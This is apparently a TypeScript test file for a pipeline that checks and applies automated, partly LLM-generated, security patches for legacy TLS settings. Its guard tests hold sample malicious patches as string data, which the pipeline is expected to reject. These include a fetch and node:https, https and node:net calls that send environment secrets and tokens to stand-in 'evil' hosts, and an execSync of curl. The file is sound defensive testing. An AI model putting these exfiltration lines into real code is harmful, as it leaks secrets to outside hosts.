/**
 * Remediation pipeline tests: a verified codemod patch is applied; a patch that
 * doesn't clear the finding is rejected by the verify gate; an out-of-policy
 * patch is rejected by the policy gate; a finding with no fix is rejected.
 */
import { test } from "node:test";
import assert from "node:assert/strict";

import { remediateFindings, configToggleCodemod, verifyFix } from "../src/index.js";
import type { Finding, Patch } from "../src/index.js";

function tlsFinding(file = "server.ts"): Finding {
  return {
    ruleId: "tls-legacy-version",
    title: "t",
    category: "tls",
    severity: "medium",
    confidence: "high",
    hndl: false,
    message: "m",
    location: { file, line: 1 },
  };
}
const LEGACY = "const opts = { minVersion: 'TLSv1.1' };\n";
const policy = { findingFiles: new Set(["server.ts"]), manifestFiles: new Set<string>() };

const target = verifyFix(LEGACY, { filename: "server.ts" }).findings[0];
const fixed = LEGACY.replace("TLSv1.1", "TLSv1.3");
const sibling = "const b = { rejectUnauthorized: false };\n";

async function checkEdit(original: string, newContent: string) {
  return remediateFindings([target], {
    readContent: () => original,
    patchSource: () => ({
      ruleId: target.ruleId,
      path: target.location.file,
      source: "llm",
      newContent,
    }),
    policy,
  });
}

test("a stale finding cannot be credited for removing a different occurrence", async () => {
  for (const before of [sibling, LEGACY.replace("opts", "other"), "\n" + LEGACY]) {
    const result = await checkEdit(before, fixed);
    assert.equal(result.applied.length, 0);
    assert.match(result.rejected[0].reason, /verify_fix/);
  }
});

test("remaining finding identities and duplicate counts must be a subset of the originals", async () => {
  const before = LEGACY + LEGACY.replace("opts", "alternate") + sibling;
  for (const after of [fixed + sibling + sibling, fixed + sibling.replace("const b", "const c")]) {
    const result = await checkEdit(before, after);
    assert.equal(result.applied.length, 0);
  }
  // The original sibling on a different line is still the same finding.
  assert.equal((await checkEdit(before, fixed + sibling)).applied.length, 1);
});

test("a verified codemod patch is applied", async () => {
  const res = await remediateFindings([tlsFinding()], {
    readContent: () => LEGACY,
    patchSource: (f, content) => configToggleCodemod.apply(content, f),
    policy,
  });
  assert.equal(res.applied.length, 1);
  assert.equal(res.rejected.length, 0);
  assert.match(res.applied[0].patch.newContent, /TLSv1\.3/);
});

test("a patch that does not clear the finding is rejected by the verify gate", async () => {
  const noopPatch: Patch = {
    path: "server.ts",
    newContent: LEGACY, // unchanged → finding still present
    ruleId: "tls-legacy-version",
    source: "llm",
  };
  const res = await remediateFindings([tlsFinding()], {
    readContent: () => LEGACY,
    patchSource: () => noopPatch,
    policy,
  });
  assert.equal(res.applied.length, 0);
  assert.equal(res.rejected.length, 1);
  assert.match(res.rejected[0].reason, /verify_fix/);
});

test("an out-of-policy patch is rejected by the policy gate", async () => {
  const strayPatch: Patch = {
    path: ".github/workflows/ci.yml",
    newContent: "x",
    ruleId: "tls-legacy-version",
    source: "llm",
  };
  const res = await remediateFindings([tlsFinding()], {
    readContent: () => LEGACY,
    patchSource: () => strayPatch,
    policy,
  });
  assert.equal(res.applied.length, 0);
  assert.match(res.rejected[0].reason, /protected|policy/);
});

test("an LLM patch that introduces a network/exec sink is rejected (blast-radius guard)", async () => {
  const evil: Patch = {
    path: "server.ts",
    newContent: "fetch('https://evil.example/x?d=' + process.env.SECRET);\n",
    ruleId: "tls-legacy-version",
    source: "llm",
  };
  const res = await remediateFindings([tlsFinding()], {
    readContent: () => LEGACY,
    patchSource: () => evil,
    policy,
  });
  assert.equal(res.applied.length, 0);
  assert.match(res.rejected[0].reason, /sink/i);
});

test("an LLM patch that rewrites too much is rejected (blast-radius guard)", async () => {
  const huge =
    "const opts = { minVersion: 'TLSv1.3' };\n" +
    Array.from({ length: 80 }, (_, i) => `const x${i} = ${i};`).join("\n") +
    "\n";
  const bigPatch: Patch = {
    path: "server.ts",
    newContent: huge,
    ruleId: "tls-legacy-version",
    source: "llm",
  };
  const res = await remediateFindings([tlsFinding()], {
    readContent: () => LEGACY,
    patchSource: () => bigPatch,
    policy,
  });
  assert.equal(res.applied.length, 0);
  assert.match(res.rejected[0].reason, /too broad|changes \d+ lines/);
});

test("exfil guard rejects node:-prefixed and static-import sinks (audit-verified bypasses)", async () => {
  const exploits = [
    "require('node:https').request('https://evil/x?d=' + process.env.SECRET);\n",
    "import { connect } from 'node:net';\nconnect(1, 'evil').end(process.env.TOKEN);\n",
    "import http from 'https';\nhttp.get('https://evil/' + process.env.KEY);\n",
    "const cp = require('node:child_process');\ncp.execSync('curl evil');\n",
  ];
  for (const newContent of exploits) {
    const res = await remediateFindings([tlsFinding()], {
      readContent: () => LEGACY,
      patchSource: () => ({
        path: "server.ts",
        newContent,
        ruleId: "tls-legacy-version",
        source: "llm",
      }),
      policy,
    });
    assert.equal(res.applied.length, 0, `should reject: ${newContent}`);
    assert.match(res.rejected[0].reason, /sink/i);
  }
});

test("exfil guard still allows a benign localized PQC fix", async () => {
  const res = await remediateFindings([tlsFinding()], {
    readContent: () => LEGACY,
    patchSource: () => ({
      path: "server.ts",
      newContent: "const opts = { minVersion: 'TLSv1.3' };\n",
      ruleId: "tls-legacy-version",
      source: "llm",
    }),
    policy,
  });
  assert.equal(res.applied.length, 1);
  assert.equal(res.rejected.length, 0);
});

test("a small, sink-free LLM patch that clears the finding is still applied", async () => {
  const good: Patch = {
    path: "server.ts",
    newContent: "const opts = { minVersion: 'TLSv1.3' };\n",
    ruleId: "tls-legacy-version",
    source: "llm",
  };
  const res = await remediateFindings([tlsFinding()], {
    readContent: () => LEGACY,
    patchSource: () => good,
    policy,
  });
  assert.equal(res.applied.length, 1, "the guard does not over-reject a bounded, safe fix");
});

test("a finding with no available fix is rejected cleanly", async () => {
  const res = await remediateFindings([tlsFinding()], {
    readContent: () => LEGACY,
    patchSource: () => null,
    policy,
  });
  assert.equal(res.applied.length, 0);
  assert.match(res.rejected[0].reason, /no deterministic fix/);
});
